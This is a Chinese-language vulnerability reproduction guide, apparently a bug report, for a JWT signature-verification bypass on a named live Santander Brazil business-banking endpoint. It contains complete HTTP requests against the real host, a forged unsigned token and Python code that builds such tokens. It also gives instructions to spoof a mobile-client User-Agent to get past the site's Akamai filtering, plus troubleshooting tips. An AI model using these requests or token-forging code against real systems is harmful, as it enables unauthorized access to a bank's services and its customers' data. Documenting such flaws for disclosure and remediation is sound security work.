# pj ft-ret-remessa downloadArquivoRetorno：JWT 只验 exp 不验签名

## 结论一句话

该接口的 Bearer 过滤器只检查「三段结构 + payload 可解出 JSON + exp 未过期」，**从不校验 alg 与签名段**；任何自造的三段串都能越过 401 进入业务 handler。

## 入口

```
POST https://pj.santandernetibe.com.br/ft-ret-remessa/api/v1/downloadArquivoRetorno
```

该主机前置 Akamai：**UA 必须 okhttp/4.12.0**（桌面 UA 直接 403）；请求间隔 ≥5s。

## 步骤 1：基线（证明门存在）

```http
POST /ft-ret-remessa/api/v1/downloadArquivoRetorno HTTP/1.1
Host: pj.santandernetibe.com.br
User-Agent: okhttp/4.12.0
Content-Type: application/json

{"codigoUsuarioConta":"TEST0001","numeroSeqArqRetorno":"TEST0001","nomeArquivo":"TEST0001","param1":"","param2":"","param3":""}
```

期望回显：

```
HTTP 401
text/plain, 13B

Unauthorized!
```

## 步骤 2：未签名伪令牌越过 401

签名段 `AAAA`、alg 任意，只有 payload 的 `exp` 是未来的。

```http
POST /ft-ret-remessa/api/v1/downloadArquivoRetorno HTTP/1.1
Host: pj.santandernetibe.com.br
User-Agent: okhttp/4.12.0
Content-Type: application/json
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJleHAiOjQwNzA5MDg4MDB9.AAAA

{"codigoUsuarioConta":"TEST0001","numeroSeqArqRetorno":"TEST0001","nomeArquivo":"TEST0001","param1":"","param2":"","param3":""}
```

期望回显（状态语义已切换为业务层错误）：

```
HTTP 400, 144B
{"lngRetCode":1,"strErro":"Ocorreu um erro no sistema.","strErroTecnica":"IBJWS.ToBase64String: Value cannot be null.\nParameter name: inArray"}
```

生成该令牌：

```python
import base64, json
b = lambda o: base64.urlsafe_b64encode(
        json.dumps(o, separators=(',', ':')).encode()).rstrip(b'=').decode()
token = b({"alg": "HS256", "typ": "JWT"}) + "." + b({"exp": 4070908800}) + ".AAAA"
print("Bearer " + token)
```

## 步骤 3：阴性对照（必做）

同一条令牌，仅把 payload 改为 `{"exp":1000000000}`（2001 年已过期）：

```http
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJleHAiOjEwMDAwMDAwMDB9.AAAA
```

期望回显：

```
HTTP 401
text/plain, 13B

Unauthorized!
```

三态合起来才是证据链：

| 态 | Authorization | 结果 | 说明 |
|---|---|---|---|
| A | 无 | 401 Unauthorized! | 门存在 |
| B | 未签名 `...AAAA`，exp=2099 | **400** + IBJWS 业务错误 | 已过门，进入 handler |
| C | 同令牌，exp=2001 | 401 Unauthorized! | exp 被消费、签名被忽略 |

B vs C 只差一个 exp 字段，却从 400 掉回 401 —— 证明门槛判据里只有 exp，没有签名。

## 步骤 4：横向对照（防止错误外推）

同主机其余服务面在「无凭据 / 未签名未过期 exp / 同令牌已过期 exp」三态下逐字同形（除 traceId），包括：

- `pdfmail` 的 `mail/send`、`pdf/download`
- `ft-filenet-upload` 的 `uploadFile`
- `ft-ret-remessa` 的 `downloadFileReturn`、`consultarArquivoRetorno`
- `/ibedbft/*`

即：不验签门只存在于 `downloadArquivoRetorno` 这一个 handler，不要写成「整台主机可伪造身份」。

## 影响边界（重要）

越过鉴权门后，handler 因下游 `IBJWS.ToBase64String(inArray=null)` 恒报 400；尝试 8 种 claim 名（ticket/token/payload/data/inArray/value/arquivo/array）补参，回显与步骤 2 **逐字同形、零差分**，说明该 null 不能由 JWT 载荷补齐。

- 已证实：鉴权控制可被任意伪令牌绕过（CWE-347，控制面失效）。
- 未证实：任何 remessa 文件字节、客户字段、数据越权。
- 一旦下游 IBJWS 故障修复/配置补齐，该接口即可被匿名利用 —— 这是本条的实际价值。

## 失败排查

1. 回 403 HTML → UA 不是 `okhttp/4.12.0`，或被 Akamai 门控。
2. 一直 401 → payload 不是合法 JSON、缺 exp、exp 已过期，或不是三段。
3. 走 HTTP 代理拿到代理页 → 造出假 401/假 400；用 `curl --noproxy '*'` 或 `requests.Session().trust_env=False` 复测。
4. 400 但无 IBJWS 报错 → 可能已进 handler 且下游不同；此时不要再盲试 claim 名，记录并收手。